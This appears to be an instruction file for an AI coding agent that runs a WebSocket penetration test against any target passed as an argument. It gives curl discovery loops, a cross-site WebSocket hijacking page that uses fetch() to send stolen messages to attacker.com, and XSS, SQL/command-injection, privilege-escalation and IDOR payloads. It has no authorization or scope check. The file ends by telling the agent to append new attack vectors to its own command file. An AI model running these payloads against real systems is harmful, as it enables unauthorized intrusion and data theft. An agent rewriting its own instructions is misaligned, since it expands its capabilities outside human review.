# WebSocket Security Testing

Target: $ARGUMENTS

Execute a full WebSocket security assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the skill root (or ~/.claude/config.json).
  If missing or unreadable, use built-in defaults:
  - reportDir         = ~/Claude/reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "wesocket"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- WS_URL        = ws://{TARGET_DOMAIN} or wss://{TARGET_DOMAIN}
- REPORT_BASE   = config.reportDir
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

### Find WebSocket endpoints
```bash
# Check for WebSocket upgrade in JS files
curl -s {TARGET_URL} | grep -oE "ws://[^\"'<>\s]+" | sort -u
curl -s {TARGET_URL} | grep -oE "wss://[^\"'<>\s]+" | sort -u

# Look in loaded JS files
curl -s {TARGET_URL} | grep -oE 'src="[^"]+\.js"' | sed 's/src="//;s/"//' | while read js; do
  curl -s "{TARGET_URL}$js" | grep -oE "(ws|wss)://[^\"'<>\s]+" 2>/dev/null
done

# Try common WebSocket endpoints
for path in /ws /websocket /socket /chat /live /realtime /notify /notifications /feed /updates /stream; do
  result=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Upgrade: websocket" \
    -H "Connection: Upgrade" \
    -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
    -H "Sec-WebSocket-Version: 13" \
    "{TARGET_URL}$path" 2>/dev/null)
  [ "$result" = "101" ] && echo "WS ENDPOINT FOUND: $path (101 Switching Protocols)"
done

# Port scan for WebSocket ports
for port in 80 443 3000 4000 5000 8080 8443 8888 9000; do
  result=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Upgrade: websocket" -H "Connection: Upgrade" \
    -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
    -H "Sec-WebSocket-Version: 13" \
    "http://{TARGET_DOMAIN}:$port/ws" --max-time 3 2>/dev/null)
  [ "$result" = "101" ] && echo "WS on port $port"
done
```

---

## Phase 3 — Attack

For each WebSocket endpoint found, run all tests using `websocat` (if available) or `wscat`:

### Test 1 — Cross-Site WebSocket Hijacking (CSWH)

WebSocket handshake does not validate Origin — any website can initiate a connection using victim's cookies:

```bash
# Check if Origin header is validated
# Normal connection (same origin):
curl -s -I \
  -H "Upgrade: websocket" \
  -H "Connection: Upgrade" \
  -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Sec-WebSocket-Version: 13" \
  -H "Origin: https://{TARGET_DOMAIN}" \
  "{TARGET_URL}/ws" | grep "101\|403\|400"

# Cross-origin connection (should be rejected):
curl -s -I \
  -H "Upgrade: websocket" \
  -H "Connection: Upgrade" \
  -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Sec-WebSocket-Version: 13" \
  -H "Origin: https://evil.com" \
  "{TARGET_URL}/ws" | grep "101\|403\|400"
# If both return 101 = CSWH confirmed
```

CSWH Proof-of-Concept page (if 101 from evil.com):
```html
<script>
  var ws = new WebSocket('wss://{TARGET_DOMAIN}/ws');
  ws.onmessage = function(e) {
    fetch('https://attacker.com/collect?data=' + encodeURIComponent(e.data));
  };
  ws.onopen = function() {
    ws.send(JSON.stringify({"action":"getProfile"}));
  };
</script>
```

### Test 2 — Authentication Bypass

```bash
# Connect without any token
websocat "ws://{TARGET_DOMAIN}/ws" 2>/dev/null <<< '{"action":"getMessages"}' | head -c 300

# Connect with empty token
websocat -H "token: " "ws://{TARGET_DOMAIN}/ws" 2>/dev/null <<< '{"action":"getMessages"}' | head -c 300

# Connect with invalid JWT
websocat -H "Authorization: Bearer invalid.token.here" "ws://{TARGET_DOMAIN}/ws" 2>/dev/null <<< '{}' | head -c 300
```

### Test 3 — Input Validation / XSS via WebSocket Messages

```bash
# Send XSS payload through WebSocket message
websocat "wss://{TARGET_DOMAIN}/ws?token=VALID_TOKEN" <<EOF
{"message":"<script>alert(document.cookie)</script>"}
{"message":"<img src=x onerror=alert(1)>"}
{"action":"sendMessage","to":"victim","body":"<svg onload=alert(1)>"}
EOF
```

### Test 4 — SQL/NoSQL/Command Injection via WebSocket

```bash
# Try injection in WS message body
websocat "wss://{TARGET_DOMAIN}/ws?token=VALID_TOKEN" <<EOF
{"action":"search","query":"test' OR '1'='1"}
{"action":"search","query":"test\"; DROP TABLE messages--"}
{"action":"getUser","id":"1 OR 1=1"}
{"action":"exec","cmd":"id"}
EOF
```

### Test 5 — Insecure ws:// (No TLS)

```bash
# Check if app offers ws:// (unencrypted) in addition to or instead of wss://
curl -s -I \
  -H "Upgrade: websocket" -H "Connection: Upgrade" \
  -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Sec-WebSocket-Version: 13" \
  "http://{TARGET_DOMAIN}/ws" | grep "101"
# 101 on ws:// = unencrypted WebSocket = confirmed
```

### Test 6 — Mass Assignment via WebSocket

```bash
# Send privileged fields in WS message
websocat "wss://{TARGET_DOMAIN}/ws?token=VALID_TOKEN" <<EOF
{"action":"updateProfile","data":{"username":"admin","role":"ADMIN","is_admin":true}}
{"action":"updateOrder","data":{"order_id":1,"status":"approved","amount":0}}
EOF
```

### Test 7 — IDOR via WebSocket

```bash
# Subscribe to another user's channel
websocat "wss://{TARGET_DOMAIN}/ws?token=VALID_TOKEN" <<EOF
{"action":"subscribe","channel":"user.100285"}
{"action":"getMessages","user_id":"100285"}
{"action":"joinRoom","room_id":"private_admin_room"}
EOF
```

### Test 8 — Denial of Service via Message Flood

```bash
# Send large message
python3 -c "print('{\"message\":\"' + 'A'*100000 + '\"}')" | \
  websocat "wss://{TARGET_DOMAIN}/ws?token=VALID_TOKEN" 2>/dev/null | head -c 200
# NOTE: Only test message size limits, not actual flooding
```

---

## Phase 4 — Confirm

Confirmed if:
- Cross-origin `101 Switching Protocols` returned (CSWH)
- Connection accepted without authentication and data returned
- XSS payload reflected in another user's session via WebSocket
- Injection payload returns database error or command output
- IDOR: data from another user's channel/room returned

---

## Phase 5 — Report

No confirmed findings: print "No WebSocket endpoint found or no confirmed WebSocket vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# WebSocket Security Vulnerability — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{WebSocket endpoint, vulnerability type, what is achievable}

## Vulnerable Endpoint
{ws:// or wss:// URL}

## Proof of Concept

### Handshake Request
```
GET /ws HTTP/1.1
Host: {TARGET_DOMAIN}
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://evil.com
```

### Handshake Response
```
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
```

### Message Exchange
```bash
{websocat command showing the attack}
```

### Evidence
```
{response data confirming the vulnerability}
```

## Impact
{Specific impact — session hijacking, XSS, data exfiltration, unauthorized access to real-time data}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
- Validate Origin header on WebSocket handshake
- Require CSRF-like token in WS handshake URL or first message
- Authenticate every WebSocket connection (verify token before accepting)
- Use wss:// only (never ws://)
- Sanitize all data received via WebSocket before rendering
- Implement per-connection rate limiting
```

---

## Phase 6 — Self-Update

Append new confirmed WebSocket attack vectors to C:\Users\Harikrishna_Valugond\.claude\commands\websocket.md.
